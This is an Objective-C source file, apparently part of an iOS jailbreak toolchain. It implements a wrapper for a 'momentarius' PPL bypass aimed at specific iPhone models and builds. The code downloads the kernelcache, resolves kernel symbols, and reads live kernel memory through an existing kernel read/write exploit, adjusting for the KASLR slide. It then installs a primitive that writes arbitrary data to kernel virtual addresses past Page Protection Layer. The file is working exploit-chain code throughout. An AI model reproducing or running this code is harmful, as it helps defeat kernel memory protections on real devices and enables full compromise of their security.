#import "MomentariusBypass.h"
#import "Logger.h"
#import "darksword.h"
#import "offsets.h"
#import "krw.h"
#import "xpf.h"
#import "jb_compat.h"
#import "momentarius.h"
#import "libgrabkernel2.h"

#import <sys/sysctl.h>
#import <UIKit/UIKit.h>

static BOOL gBypassAttempted = NO;
static BOOL gBypassActive = NO;
static NSString *gBypassStatus = @"not started";

static BOOL TTStringEquals(const char *a, const char *b) {
    return a && b && strcmp(a, b) == 0;
}

BOOL MomentariusBypassSupported(void) {
    char build[64] = {0};
    char machine[64] = {0};
    size_t buildSize = sizeof(build);
    size_t machineSize = sizeof(machine);
    if (sysctlbyname("kern.osversion", build, &buildSize, NULL, 0) != 0) return NO;
    if (sysctlbyname("hw.machine", machine, &machineSize, NULL, 0) != 0) return NO;

    BOOL buildOk = TTStringEquals(build, "24B119") || TTStringEquals(build, "24B156");
    BOOL machineOk =
        TTStringEquals(machine, "iPhone12,3") ||
        TTStringEquals(machine, "iPhone12,5") ||
        (TTStringEquals(machine, "iPhone12,1") && TTStringEquals(build, "24B156"));
    return buildOk && machineOk;
}

static NSString *TTKernelcachePath(void) {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    return [docs stringByAppendingPathComponent:@"kernelcache"];
}
static BOOL gKernelcachePrepared = NO;

// Pure userland pre-fetch: downloads kernelcache + sptm.im4p + txm.im4p into
// Documents. Safe to call BEFORE the kernel exploit (no kernel state touched),
// so the long network phase never runs with the exploit armed, and a screen
// lock / suspension during the download cannot leave the kernel mid-state.
BOOL MomentariusBypassPrepareKernelcache(void) {
    if (gKernelcachePrepared) return YES;
    NSString *kc = TTKernelcachePath();
    NSFileManager *fm = [NSFileManager defaultManager];
    if ([fm fileExistsAtPath:kc]) {
        gKernelcachePrepared = YES;
        return YES;
    }
    if (!MomentariusBypassSupported()) return NO;

    LOG_INFO("momentarius: pre-fetching kernelcache + SPTM/TXM (userland)");
    NSString *docs = kc.stringByDeletingLastPathComponent;
    BOOL got = grab_images(docs);
    if (!got || ![fm fileExistsAtPath:kc]) {
        LOG_ERROR("momentarius: kernelcache pre-fetch failed (grab_images => %d)", got);
        return NO;
    }
    NSNumber *size = nil;
    [[NSURL fileURLWithPath:kc] getResourceValue:&size forKey:NSURLFileSizeKey error:nil];
    LOG_INFO("momentarius: kernelcache ready (%llu bytes)", size.unsignedLongLongValue);
    gKernelcachePrepared = YES;
    return YES;
}

static BOOL TTEnsureKernelcache(void) {
    NSString *kc = TTKernelcachePath();
    if ([[NSFileManager defaultManager] fileExistsAtPath:kc]) return YES;
    // Fallback when the pre-exploit pre-fetch was skipped or failed.
    LOG_INFO("momentarius: kernelcache missing — downloading now (exploit armed)");
    return MomentariusBypassPrepareKernelcache() &&
           [[NSFileManager defaultManager] fileExistsAtPath:kc];
}

static BOOL TTEnsureXPF(void) {
    if (gXPF.kernel) return YES;
    NSString *kc = TTKernelcachePath();
    if (![[NSFileManager defaultManager] fileExistsAtPath:kc]) return NO;
    int rc = terminus_xpf_start(kc);
    if (rc != 0) {
        LOG_ERROR("momentarius: terminus_xpf_start failed: %s", xpf_get_error());
        return NO;
    }
    return gXPF.kernel != NULL;
}

// Resolve the boot constants momentarius + the translation cache need.
// Values come from the exact kernelcache via XPF; the pointer values are read
// from the live kernel with the (already active) Terminus KRW.
static BOOL TTCaptureBootConstants(void) {
    if (gBoot.ready) return YES;

    uint64_t cpuTtepSym = xpf_item_resolve("kernelSymbol.cpu_ttep");
    uint64_t virtBaseSym = xpf_item_resolve("kernelSymbol.gVirtBase");
    uint64_t physBaseSym = xpf_item_resolve("kernelSymbol.gPhysBase");
    uint64_t physSizeSym = xpf_item_resolve("kernelSymbol.gPhysSize");
    uint64_t ptovSym = xpf_item_resolve("kernelSymbol.ptov_table");
    uint64_t ptrMask = xpf_item_resolve("kernelConstant.pointer_mask");
    uint64_t vmMapPmap = xpf_item_resolve("kernelStruct.vm_map.pmap");

    LOG_INFO("momentarius xpf: cpu_ttep=%llx virtBase=%llx physBase=%llx physSize=%llx ptov=%llx pmask=%llx vmpmap=%llx",
             cpuTtepSym, virtBaseSym, physBaseSym, physSizeSym, ptovSym, ptrMask, vmMapPmap);

    if (!cpuTtepSym || !virtBaseSym || !physBaseSym || !physSizeSym) {
        LOG_ERROR("momentarius: boot symbol resolution failed");
        return NO;
    }

    // XPF reports unslid kernelcache addresses; add the KASLR slide for the
    // live kernel (same convention as offsets.c: runtime = slide + xpf value).
    uint64_t slide = ds_get_kernel_slide();
    uint64_t cpuTTEP = ds_kread64(cpuTtepSym + slide);
    uint64_t virtBase = ds_kread64(virtBaseSym + slide);
    uint64_t physBase = ds_kread64(physBaseSym + slide);
    uint64_t physSize = ds_kread64(physSizeSym + slide);
    if (!cpuTTEP || !virtBase || !physBase || !physSize) {
        LOG_ERROR("momentarius: boot constants invalid (cpuTTEP=%llx virtBase=%llx physBase=%llx physSize=%llx)",
                  cpuTTEP, virtBase, physBase, physSize);
        return NO;
    }
    // Fail closed on anything that would make momentarius walk a wrong page
    // table: cpu_ttep must be a physical address inside RAM, and the slide
    // must be page aligned.
    if ((slide & 0x3FFFULL) != 0 || (cpuTTEP >> 60) != 0 ||
        cpuTTEP < physBase || (cpuTTEP - physBase) >= physSize) {
        LOG_ERROR("momentarius: sanity check failed (slide=%llx cpuTTEP=%llx physBase=%llx physSize=%llx)",
                  slide, cpuTTEP, physBase, physSize);
        return NO;
    }

    gBoot.physBase = physBase;
    gBoot.physSize = physSize;
    gBoot.virtBase = virtBase;
    gBoot.cpuTTEP = cpuTTEP;
    gBoot.pointerMask = ptrMask ? ptrMask : pac_mask;
    gBoot.ptovTable = ptovSym ? (ptovSym + slide) : 0;
    gBootVmMapPmapOffset = (uint32_t)vmMapPmap;
    gBoot.ready = YES;

    momentarius_translation_init();

    uint64_t kb = ds_get_kernel_base();
    uint64_t kbpa = kvtophys(kb);
    LOG_INFO("momentarius boot: physBase=%llx physSize=%llx virtBase=%llx cpuTTEP=%llx pointerMask=%llx",
             physBase, physSize, virtBase, cpuTTEP, gBoot.pointerMask);
    LOG_INFO("momentarius translation: kernel_base=%llx -> pa=%llx", kb, kbpa);
    if (kbpa == 0) {
        gBoot.ready = NO;
        return NO;
    }
    return YES;
}

BOOL MomentariusBypassEnsure(NSError **error) {
    if (gBypassActive) return YES;

    if (!MomentariusBypassSupported()) {
        gBypassStatus = @"unsupported device/build";
        if (error) {
            *error = [NSError errorWithDomain:@"Momentarius" code:-10 userInfo:@{
                NSLocalizedDescriptionKey : @"momentarius PPL bypass is only for iPhone12,1/12,3/12,5 on 24B156 (or 12,3/12,5 on 24B119)"
            }];
        }
        return NO;
    }

    if (gBypassAttempted && !gBypassActive) {
        gBypassStatus = @"previous attempt failed";
        if (error) {
            *error = [NSError errorWithDomain:@"Momentarius" code:-11 userInfo:@{
                NSLocalizedDescriptionKey : gBypassStatus
            }];
        }
        return NO;
    }
    if (!ds_is_ready()) {
        gBypassStatus = @"KRW not ready";
        if (error) *error = [NSError errorWithDomain:@"Momentarius" code:-1 userInfo:@{NSLocalizedDescriptionKey : gBypassStatus}];
        return NO;
    }

    if (!TTEnsureKernelcache()) {
        gBypassStatus = @"kernelcache unavailable";
        if (error) *error = [NSError errorWithDomain:@"Momentarius" code:-2 userInfo:@{NSLocalizedDescriptionKey : gBypassStatus}];
        return NO;
    }
    if (!TTEnsureXPF()) {
        gBypassStatus = @"XPF start failed";
        if (error) *error = [NSError errorWithDomain:@"Momentarius" code:-3 userInfo:@{NSLocalizedDescriptionKey : gBypassStatus}];
        return NO;
    }
    if (!TTCaptureBootConstants()) {
        gBypassStatus = @"boot constants unavailable";
        if (error) *error = [NSError errorWithDomain:@"Momentarius" code:-4 userInfo:@{NSLocalizedDescriptionKey : gBypassStatus}];
        return NO;
    }

    gBypassAttempted = YES;
    LOG_INFO("momentarius: starting PPL bypass");
    int r = momentarius_bypass_init();
    if (r != 0 || !momentarius_pplwrite_ready()) {
        gBypassStatus = [NSString stringWithFormat:@"PPL bypass failed (%d)", r];
        LOG_ERROR("momentarius: %s", gBypassStatus.UTF8String);
        if (error) *error = [NSError errorWithDomain:@"Momentarius" code:-5 userInfo:@{NSLocalizedDescriptionKey : gBypassStatus}];
        return NO;
    }

    gBypassActive = YES;
    gBypassStatus = @"PPL bypass active";
    LOG_INFO("momentarius: PPL bypass active — physical write primitive installed");
    return YES;
}

BOOL MomentariusBypassIsActive(void) {
    return gBypassActive && momentarius_pplwrite_ready();
}

BOOL MomentariusBypassWriteKernelVA(uint64_t kva, const void *data, size_t size) {
    if (!MomentariusBypassIsActive()) return NO;
    int r = momentarius_pplwrite_kva(kva, data, size);
    if (r != 0) {
        LOG_ERROR("momentarius: PPL write to 0x%llx (%zu bytes) failed: %d", kva, size, r);
        return NO;
    }
    return YES;
}

void MomentariusBypassCleanup(void) {
    if (!gBypassActive) return;
    momentarius_bypass_deinit();
    gBypassActive = NO;
    gBypassStatus = @"deinitialized";
}

NSString *MomentariusBypassStatusText(void) {
    return gBypassStatus ?: @"unknown";
}
